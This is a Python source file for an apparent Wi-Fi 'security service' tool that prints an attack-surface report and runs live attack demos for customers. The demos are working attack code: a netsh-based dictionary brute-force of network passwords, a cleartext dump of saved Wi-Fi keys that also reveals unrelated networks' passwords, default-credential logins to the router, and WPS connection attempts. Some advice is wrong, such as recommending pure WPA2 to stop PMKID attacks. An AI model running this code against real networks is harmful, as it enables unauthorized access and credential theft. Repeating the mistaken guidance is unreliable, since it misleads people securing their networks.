"""Live attack demonstrations and advanced attack surface detection."""

import os
import re
import subprocess
import urllib.request
import urllib.error
import base64
import random
import string
from datetime import datetime


class AdvancedAttackDetector:
    def scan_attack_surface(self, network, all_networks):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        out.append(f"COMPREHENSIVE ATTACK SURFACE ANALYSIS\nTarget: {ssid}\n")

        # PMKID
        out.append("1. PMKID ATTACK (WPA3 Transition Mode)")
        if 'wpa2' in auth:
            out.append("   VULNERABLE: If router supports WPA3 transition mode")
            out.append("   Attackers extract PMKID from first EAPOL frame")
            out.append("   No client interaction needed - just proximity")
            out.append("   FIX: Disable WPA3 transition mode, use pure WPA2 or WPA3")
        elif 'wpa3' in auth:
            out.append("   WPA3-only is resistant to PMKID attacks")
        else:
            out.append("   N/A for this encryption type")

        # Hidden SSID
        out.append(f"\n2. HIDDEN SSID")
        if len(ssid) < 2 or ssid == 'Unknown':
            out.append("   Hidden SSID detected - NOT secure, easily discoverable")
        else:
            out.append("   SSID is broadcast normally")

        # Evil Twin
        out.append(f"\n3. EVIL TWIN / ROGUE AP")
        similar = []
        for net in all_networks:
            if net != network:
                o = net.get('ssid', '')
                if ssid.lower() in o.lower() or o.lower() in ssid.lower():
                    similar.append(o)
        if similar:
            out.append(f"   SIMILAR SSIDs nearby: {', '.join(similar[:3])}")
            out.append("   FIX: Use WPA3 (SAE prevents rogue AP auto-connect)")
        else:
            out.append("   No similar SSIDs detected nearby")

        # KRACK
        out.append(f"\n4. KRACK ATTACK (Key Reinstallation)")
        if 'wpa2' in auth:
            out.append("   WPA2 vulnerable to KRACK (CVE-2017-13077-13082)")
            out.append("   FIX: Ensure ALL devices are patched, upgrade to WPA3")

        # FragAttacks
        out.append(f"\n5. FRAGATTACKS")
        out.append("   All WiFi since 1997 affected (12 CVEs: CVE-2020-24586-26147)")
        out.append("   FIX: Update router firmware (post-May 2021)")

        # DNS
        out.append(f"\n6. DNS SECURITY")
        try:
            result = subprocess.run(['nslookup', 'google.com'], capture_output=True, text=True, timeout=10)
            dns = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if dns:
                out.append(f"   DNS Server: {dns[0]}")
                secure = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9']
                if any(sd in dns[0] for sd in secure):
                    out.append("   Using known secure DNS provider")
                else:
                    out.append("   Using ISP DNS - may log browsing")
                    out.append("   FIX: Configure DNS to 1.1.1.1 (Cloudflare)")
        except: pass

        # Deauth
        out.append(f"\n7. DEAUTHENTICATION ATTACK")
        if 'wpa2' in auth and 'wpa3' not in auth:
            out.append("   WPA2 vulnerable to deauth attacks")
            out.append("   Used to capture WPA handshake for cracking")
            out.append("   FIX: Enable 802.11w (PMF) on router")
        elif 'wpa3' in auth:
            out.append("   WPA3 includes mandatory PMF")

        # Summary
        out.append(f"\n{'='*60}\nATTACK SURFACE SUMMARY")
        risks = []
        if 'wpa2' in auth: risks.extend(["PMKID attack possible", "KRACK if unpatched", "Deauth attacks"])
        if similar: risks.append("Evil twin risk")
        risks.append("FragAttacks (all WiFi)")
        for r in risks: out.append(f"   {r}")
        out.append(f"\nPROFESSIONAL RECOMMENDATIONS:")
        out.append("   Priority 1: Upgrade to WPA3 if supported")
        out.append("   Priority 2: Enable 802.11w (PMF)")
        out.append("   Priority 3: Update all firmware")
        out.append("   Priority 4: Use secure DNS (1.1.1.1)")
        return '\n'.join(out)


class AttackDemo:
    def __init__(self, wordlist_manager):
        self.wordlist_manager = wordlist_manager

    def _banner(self, title):
        return f"\n{'='*60}\n  {title}\n{'='*60}\n"

    def _fix_section(self, attack_name, fixes, success=False):
        out = [f"\n{'-'*50}"]
        if success:
            out.append(f"\nATTACK SUCCEEDED: {attack_name}")
            out.append(f"\nREMEDIATION - Here's how we fix this:")
        else:
            out.append(f"\n{attack_name} - Recommendations:")
        for i, fix in enumerate(fixes, 1): out.append(f"  {i}. {fix}")
        out.append(f"\nOur security service can implement all fixes for you.")
        return '\n'.join(out)

    def demo_wps_attack(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        log(self._banner(f"LIVE DEMO: WPS PIN ATTACK on '{ssid}'"))
        log("What we're doing: Attempting to connect via WPS PIN vulnerability\n")

        log("STEP 1: Scanning for WPS...")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            if ssid.lower() not in result.stdout.lower():
                log("   Network not found")
                return self._fix_section("WPS", ["Disable WPS in router settings"])
        except: pass

        log("\nSTEP 2: Attempting WPS connection...")
        log(f"   Running: netsh wlan connect name=\"{ssid[:20]}\" wps=yes")
        try:
            result = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                                  capture_output=True, text=True, timeout=20)
            output = (result.stdout + result.stderr).lower()
            if 'wps' in output:
                log("   WPS is AVAILABLE on this router!")
                if 'success' in output or 'completed' in output:
                    log("   WPS CONNECTION SUCCEEDED! Connected WITHOUT password!")
                    return self._fix_section("WPS Attack", [
                        "DISABLE WPS immediately in router admin panel",
                        "Navigate to Wireless > WPS > Disable",
                        "Use WPA3 if supported (no WPS)"
                    ], success=True)
                else:
                    log("   WPS detected but connection not confirmed")
            else:
                log("   WPS appears disabled - good!")
        except Exception as e:
            log(f"   WPS check: {str(e)[:80]}")
        return self._fix_section("WPS", ["Verify WPS is disabled in router settings"])

    def demo_dictionary_attack(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()

        log(self._banner(f"LIVE DEMO: DICTIONARY ATTACK on '{ssid}'"))
        log("What we're doing: Trying to connect using common passwords\n")

        if 'open' in auth:
            log("   Network has NO password - trivially accessible!")
            return self._fix_section("Open Network", [
                "Enable WPA2-AES or WPA3 encryption immediately"
            ], success=True)

        passwords = self.wordlist_manager.get_passwords() if self.wordlist_manager else ["password", "12345678"]
        log(f"STEP 1: Loaded {len(passwords):,} passwords from attack dictionary")
        log("\nSTEP 2: Attempting connections...")
        log(f"   Sample passwords: {', '.join(passwords[:5])} ...")

        found = None
        tried = 0
        for pw in passwords:
            if not pw or len(pw) < 8: continue
            tried += 1
            if tried % 50 == 0: log(f"   Progress: {tried} tried...")
            try:
                xml = f"""<?xml version="1.0"?><WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1"><name>{ssid}</name><SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig><connectionType>ESS</connectionType><connectionMode>auto</connectionMode><MSM><security><authEncryption><authentication>WPA2PSK</authentication><encryption>AES</encryption><useOneX>false</useOneX></authEncryption><sharedKey><keyType>passPhrase</keyType><protected>false</protected><keyMaterial>{pw}</keyMaterial></sharedKey></security></MSM></WLANProfile>"""
                pf = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), f'_nsa_demo_{ssid[:8]}.xml')
                with open(pf, 'w') as f: f.write(xml)
                subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={pf}'], capture_output=True, timeout=10)
                r = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}'], capture_output=True, text=True, timeout=15)
                subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                try: os.remove(pf)
                except: pass
                if 'success' in r.stdout.lower(): found = pw; break
            except:
                try: subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                except: pass

        if found:
            log(f"\n   PASSWORD FOUND: '{found}' after {tried} attempts!")
            return self._fix_section("Dictionary Attack", [
                "CHANGE password to 12+ random characters immediately",
                "Use uppercase + lowercase + numbers + symbols",
                f"Suggested: {self._gen_strong_pw()}"
            ], success=True)
        else:
            log(f"\n   Password NOT found in {tried} attempts")
            return self._fix_section("Dictionary Attack", [
                "Password survived basic dictionary attack",
                "Still recommend: 12+ random characters, WPA3"
            ])

    def demo_extract_passwords(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        log(self._banner(f"LIVE DEMO: EXTRACT SAVED PASSWORDS"))
        log(f"Target: {ssid}")
        log("What we're doing: Extracting WiFi passwords stored on this PC\n")

        log("STEP 1: Listing saved WiFi profiles...")
        log("   Command: netsh wlan show profiles")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line: profiles.append(m.group(1).strip())
            log(f"   Found {len(profiles)} saved profiles:")
            for p in profiles: log(f"     - {p}")

            log(f"\nSTEP 2: Extracting passwords...")
            log(f"   Command: netsh wlan show profile name=\"SSID\" key=clear\n")
            found_any = False
            for profile in profiles:
                if ssid.lower() in profile.lower():
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    pw = "Not found"
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: pw = m.group(1).strip()
                    log(f"   Network: {profile}  |  Password: {pw}")
                    found_any = True
            if not found_any:
                log(f"   '{ssid}' not saved on this PC")
                for profile in profiles[:3]:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: log(f"   Example - {profile}: {m.group(1).strip()}"); break
            log(f"\n   DEMONSTRATION COMPLETE!")
            log(f"   Anyone with PC access can see ALL WiFi passwords!")
            return self._fix_section("Password Extraction", [
                "Use a strong Windows login password",
                "Lock PC when unattended (Win+L)",
                "Don't let others use your admin account"
            ], success=True)
        except Exception as e:
            log(f"   Error: {str(e)[:80]}")
        return self._fix_section("Password Extraction", ["Lock your PC", "Use strong Windows password"])

    def demo_router_takeover(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        log(self._banner(f"LIVE DEMO: ROUTER ADMIN TAKEOVER"))
        log(f"Target: {ssid}")
        log("What we're doing: Attempting to log into router with default credentials\n")

        log("STEP 1: Finding the router...")
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0': gateway = m.group(1); break
        except: pass
        if not gateway: gateway = '192.168.1.1'
        log(f"   Router at: {gateway}")

        log(f"\nSTEP 2: Trying default credentials...")
        for username, password in [('admin','admin'),('admin','password'),('admin','1234'),
                                     ('admin','jiocentrum'),('root','admin'),('admin','')]:
            try:
                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()
                req = urllib.request.Request(url, headers={'Authorization': f'Basic {auth}', 'User-Agent': 'Mozilla/5.0'})
                response = urllib.request.urlopen(req, timeout=5)
                content = response.read().decode('utf-8', errors='ignore')[:500].lower()
                if 'login' not in content and 'password' not in content:
                    log(f"\n   ROUTER ACCESSIBLE!")
                    log(f"   Credentials: {username} / {password}")
                    log(f"   We just logged into your router!")
                    return self._fix_section("Router Takeover", [
                        "CHANGE router admin password immediately",
                        "Change admin username if possible",
                        "Disable remote administration",
                        f"Access your router: http://{gateway}"
                    ], success=True)
            except urllib.error.HTTPError: continue
            except: continue

        log(f"\n   Could not access router with default credentials - good!")
        return self._fix_section("Router Takeover", [
            "Admin password appears secure",
            "Still recommend: Change periodically, disable remote admin"
        ])

    def demo_all_attacks(self, network, all_networks, log):
        ssid = network.get('ssid', 'Unknown')
        log("="*60)
        log("     LIVE ATTACK DEMONSTRATION - ALL ATTACKS")
        log("="*60)
        log(f"\n  Target: {ssid}")
        log(f"  Date: {datetime.now().strftime('%Y-%m-%d %H:%M')}\n")

        demos = [
            ("DEMO 1/4: WPS PIN Attack", self.demo_wps_attack),
            ("DEMO 2/4: Dictionary Attack", self.demo_dictionary_attack),
            ("DEMO 3/4: Password Extraction", self.demo_extract_passwords),
            ("DEMO 4/4: Router Takeover", self.demo_router_takeover),
        ]
        success_count = 0
        for name, demo_func in demos:
            log(f"\n{'#'*60}\n  {name}\n{'#'*60}")
            result = demo_func(network, log)
            if 'ATTACK SUCCEEDED' in result: success_count += 1

        log(f"\n{'='*60}")
        log(f"\nDEMONSTRATION SUMMARY FOR CUSTOMER\n")
        log(f"  Network: {ssid}")
        log(f"  Attacks Demonstrated: 4")
        log(f"  Successful Attacks: {success_count}/4")
        if success_count > 0:
            log(f"\n  YOUR NETWORK HAS {success_count} VULNERABILITIES!")
            log(f"\n  WE CAN FIX THIS:")
            log(f"  Our security service will patch all vulnerabilities")
        else:
            log(f"\n  No immediate vulnerabilities found!")
            log(f"  We recommend regular audits and WPA3 upgrade.")
        return ""

    def _gen_strong_pw(self):
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
        return ''.join(random.choice(chars) for _ in range(16))
